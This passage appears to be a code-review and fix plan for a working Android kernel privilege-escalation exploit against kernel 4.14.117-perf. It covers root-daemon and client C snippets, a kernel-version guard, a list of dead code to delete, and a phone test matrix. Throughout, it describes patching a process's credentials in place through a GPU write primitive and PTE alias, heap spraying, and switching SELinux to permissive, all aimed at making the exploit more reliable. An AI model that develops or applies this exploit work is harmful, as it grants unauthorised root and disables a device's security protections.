selected one (it is in `slots[]`), so the explicit kill is only needed when `created == 0`.

### 3.10 Worker child signals/env (Bugs #10, #11)

```c
/* serve_connection child, 1381-1393 */
if (envp[0] != NULL)
    environ = envp;
set_root_env();
unsetenv("LD_PRELOAD");
unsetenv("LD_LIBRARY_PATH");
unsetenv("LD_DEBUG");
unsetenv("LD_ASSUME_KERNEL");
unsetenv("MALLOC_CHECK_");
unsetenv("MALLOC_PERTURB_");
signal(SIGPIPE, SIG_DFL);
signal(SIGHUP, SIG_DFL);
if (joined != NULL) { ... execv ... } else { ... execv ... }
```

### 3.11 Daemon poll + reap (Bug #9)

```c
for (;;) {
    struct pollfd pfd = {.fd = root_listener, .events = POLLIN};
    int pr = poll(&pfd, 1, 1000);
    while (waitpid(-1, NULL, WNOHANG) > 0)
        ;
    if (pr <= 0)
        continue;
    int conn = accept4(root_listener, NULL, NULL, SOCK_CLOEXEC);
    ...
}
```

### 3.12 Client connect/auth timeouts + closed std fds (Bugs #14, #15)

```c
/* client_connect 1552-1560 */
for (unsigned int i = 0; i < 20; ++i) {
    fd = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (fd < 0) return -1;
    if (connect(fd, (struct sockaddr *)&address, length) == 0) return fd;
    int e = errno;
    close(fd);
    if (e == EACCES || e == EPERM) { errno = e; return -1; }
    usleep(50000);
}
errno = ECONNREFUSED;
return -1;
```

```c
/* run_client before building fds[] at 1627 */
for (int s = 0; s < 3; ++s) {
    if (fcntl(s, F_GETFD) == -1 && errno == EBADF) {
        int n = open("/dev/null", s == 0 ? O_RDONLY : O_WRONLY);
        if (n >= 0) { if (n != s) { dup2(n, s); close(n); } }
    }
}
```

Auth read (1607-1612): `poll()` the socket for up to 30 s before `read_full`, with
`"vsmart root daemon: no handshake (timeout; exploit still running?)"` on timeout.

### 3.13 Cred sanity (optional hardening, [TEST])

At 871-876 add `usage != 2` to the rejection condition (the plain-fork cred from `copy_creds` is
guaranteed usage 2 per `cred_refcount_analysis.md` §2.4/§8; the check rejects a freed/reallocated cred
slab slot that happens to look right). Also could require `(cred_address & 7) == 0` and
`(q[15] >> 48) == 0xffff` (security blob, non-null for SELinux).

### 3.14 Kernel guard (P2-18)

```c
static int check_kernel(void)
{
    char buf[160] = {0};
    int fd = open("/proc/version", O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0) return -1;
    if (strstr(buf, "4.14.117-perf") == NULL) {
        fprintf(stderr, "unsupported kernel: %s", buf);
        return -1;
    }
    return 0;
}
```

Call in `main` right after the `su` branch (before parsing attempts / binding the listener), exit 2 on
failure.

---

## 4. Dead code to delete (safe, shrinks binary and removes the OOB bug)

| Lines | Item |
|---|---|
| 984-1004 | `start_socket_holder()` and `static int socket_fds[16384]` (285) |
| 1719-1730 | `for (storage_round = 0; storage_round < 1 ...)` wrapper — inner `if (storage_round != 0)` unreachable; replace with the plain scan body |
| 1672-1673, 1765-1792, 1786-1788 | UDP-storage scan (`storage_gpu_va`, `storage_kernel_base`, `UDP_PROT_NOKASLR`, `udp` block) — only readers are the dead blocks below; also removes the OOB read (Bug #4) and ~32M futile loop iterations |
| 1864-1911 | unreachable `fake_cred` block after `goto grant_root` (1863) |
| 1977-2016 | unreachable `privileged_cred` block after `goto selinux_ready` (1976) |
| 2017-2037 | unreachable "init-domain setenforce" block |
| 59-60, 55-57, 87-89, 92 | unused: `INIT_TASK_NOKASLR`, `INIT_CRED_NOKASLR`, `FAKE_CRED_OFFSET`, `FAKE_TSEC_OFFSET`, `FAKE_SID`, `ROOT_USER_NOKASLR`, `INIT_USER_NS_NOKASLR`, `INIT_GROUPS_NOKASLR`, `KERNEL_PHYS_TEXT` (verify with grep before deleting) |
| 283, 2069-2070 | `root_log_fd` (never opened) |
| 238-266 | unused `shared_state` fields: `child_step`, `observed_uid`, `sid_seq`, `sid_ack`, `sid_result`, `current_sid`, `broker_pid`, `command_seq`, `command_done`, `command_ack`, `child_status`, `exec_stage`, `exec_errno`, `eventfd_ready`, `task_list`, `init_task`, `selected_comm`, `command[4096]`, `daemon_errno`; keep `selected_index` or replace with a local `slot` |
| 1670, 1675, 1835-1840 | `task_candidates` is always 1 (task matching is skipped once `found_va != 0`); simplify to one `TASK_FOUND` print |

After deletion rerun the exact build (`-Wall -Wextra` should still be 0 warnings) and one phone run.

---

## 5. What is already solid (do not regress)

* In-place cred patch keeps `usage` and all pointer fields; readback verifies `q[0]`, all three cap sets,
  `session_keyring`, `security`, `user_ns` (871-901); `cred_refcount_analysis.md` confirms the fork path
  copies the cred via `prepare_creds` with balanced `key_get`/`key_put`, and killing the daemon leaves no
  dangling refs.
* Bounded protocol parsing: `argc <= 256`, `envc <= 512`, string <= 64 KiB, cumulative request <= 1 MiB
  (110-113, 1185-1209); `read_full`/`write_full` handle partial I/O and `EINTR`.
* `SO_PEERCRED` gate on every connection before the `'A'`; handshake before reading the request
  (1307-1318); uid 0/2000 only.
* All sockets/conns are CLOEXEC (client socket, listener, `accept4`, received fds `MSG_CMSG_CLOEXEC`,
  cwd fd); the worker closes the connection before `execv`; the daemon closes inherited fds 3..255.
* GPU write self-test before trusting the primitive (1698-1708); PTE alias PTE restored on every exit
  path (`pte_window_close` in `out_gpu` 2058-2059 covers early returns in `disable_selinux_*`).
* Equal `real_cred`/`cred` pointers kept (`task->cred == task->real_cred` stays true); no `init_cred`.
* Idempotent start (`ROOT_DAEMON_ALREADY_RUNNING`, exit 0), SIGHUP ignored in the exploit parent so a
  dropped adb shell does not kill it, spray children have `PDEATHSIG` + `getppid()==1` guard + `alarm(900)`,
  `stop_spray` reaps before exit.

---

## 6. Suggested phone test matrix for the [TEST] items

1. Baseline run on a fresh boot: expect identical log line sequence to `v3_run.log`, `ROOT_OK`,
   `ROOT_DAEMON_DETACHED`; `su -c id` -> uid 0; `su -c 'echo x > /data/local/tmp/t'`; `su --ping` rc 0;
   `getenforce` Permissive.
2. Fault injection for Bug #1/#2: temporarily set `JUNIPER_ATTEMPTS=1` and (on a scratch build only)
   force `pte_window_open` to skip candidate 0 / add a 15 s sleep, verify the parent kills the selected
   child, returns non-zero, and an immediate re-run binds the socket (no `EADDRINUSE`).
3. Reclaim retry: on a boot where the first round reports `Reclaim incomplete`, verify
   `RECLAIM_RETRY` runs, check `dmesg` WARN/oops count stays flat and no kernel oops; if KGSL cannot
   survive a second race, keep `rounds = 1` default and document the reboot requirement.
4. NPROC: launch with several extra shell processes / repeated `sh -c 'sleep 600 &'` to shrink uid-2000
   headroom, verify `SPRAY_TARGET`/`tasks_created` log and early warning.
5. Daemon hardening: with old binary in place, run new client -> expect clear "protocol mismatch";
   `su -c id 2>&-` -> works; client while exploit is mid-scan -> times out with clear message instead of
   hanging; `juniper_root su -c 'kill -9 <daemon>'` -> dmesg unchanged; `su -c 'echo 1 > /sys/fs/selinux/enforce'`
   to check the documented restore path.
6. Malformed SCM_RIGHTS (host-side or on-device small test program): send 1 fd, 5 fds, 0-byte + cmsg,
   garbage header; verify no fd growth in `vsmart_rootd` workers (`/proc/<pid>/fd` before/after burst) and
   clean replies.
7. Keyring self-check: expect created/unlinked file ok and `keyring_errno=0`; `su -c /data/local/tmp/keyprobe`
   still shows the shell session keyring and `fscrypt:` logon keys.
8. Build gate: the documented `zig cc ... -Wall -Wextra` command must stay at 0 warnings after each change.
